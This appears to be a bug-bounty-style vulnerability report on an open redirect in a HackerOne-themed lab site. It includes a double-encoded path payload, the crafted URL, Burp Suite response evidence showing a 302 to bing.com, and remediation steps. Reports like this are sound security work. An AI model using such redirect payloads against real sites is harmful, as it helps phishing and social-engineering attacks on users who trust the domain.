## Title
Open Redirect on HackerOne

## Description
**Affected URL:** https://stranger.pwnedbox.site/

The application is vulnerable to an Open Redirect through URL path manipulation. By supplying a crafted path containing encoded forward slashes and an external hostname, an attacker can cause the application to respond with an HTTP 302 redirect to an external website.

The behavior was confirmed using Burp Suite Intruder. The server returned a `302 Found` response with the `Location` header pointing to `////bing.com`, and the browser subsequently navigated to Bing.

## Steps to Reproduce

1. Open the following crafted URL in your browser:

   `https://stranger.pwnedbox.site//%252f%252fbing%2ecom`
2. Submit the request.
3. Observe the HTTP 302 redirect.
4. Verify that the browser navigates to Bing.

## POC (Proof of Concept)

**Lab Address:** https://stranger.pwnedbox.site/

**HTTP Method:** GET

**Vulnerable Component:** URL path handling

**Payload:**
```text
//%252f%252fbing%2ecom
```

**Crafted URL:**
```text
https://stranger.pwnedbox.site//%252f%252fbing%2ecom
```

**HTTP Response Evidence:**
```http
HTTP/2 302 Found
Location: ////bing.com
```

**Observed Result:**

The server responds with HTTP 302 and redirects the browser to the external Bing website. This confirms that a crafted URL path can trigger an external redirect.

**Screenshot Evidence:**
1. HackerOne-themed lab homepage showing the original application.
<img width="1919" height="969" alt="image" src="https://github.com/user-attachments/assets/7765e2b7-ee0a-4f91-a8aa-ba78bb8d9de8" />

2. Burp Suite Intruder results showing multiple payload variations returning HTTP 302 responses and Burp Suite request and response showing the crafted path and `Location: ////bing.com` header.
<img width="1913" height="1019" alt="image" src="https://github.com/user-attachments/assets/9e1ba245-a095-4d75-a609-6377fc4e8c59" />

3. Browser showing the crafted URL on the lab domain.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/6fb1b286-41d2-4c43-bf51-741871ac09b9" />

4.  Browser displaying Bing after the redirect.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/c414f5ba-98cb-4b12-896f-a7d9ef6369dc" />


## Impact

- It allows attackers to redirect users from a trusted application domain to attacker-controlled websites.
- It can be abused in phishing campaigns because malicious links appear to originate from the trusted application.
- It may lead to credential theft, social engineering, or malware distribution.
- It can reduce user trust in the application and its domain.

## Remediation

1. Validate and restrict redirect destinations using a strict allowlist of trusted domains.
2. Reject external hostnames supplied through URL path manipulation.
3. Normalize and validate URL paths before processing redirects.
4. Use predefined internal redirect paths instead of constructing redirect destinations from untrusted input.
5. Return a safe default page when a redirect destination fails validation.
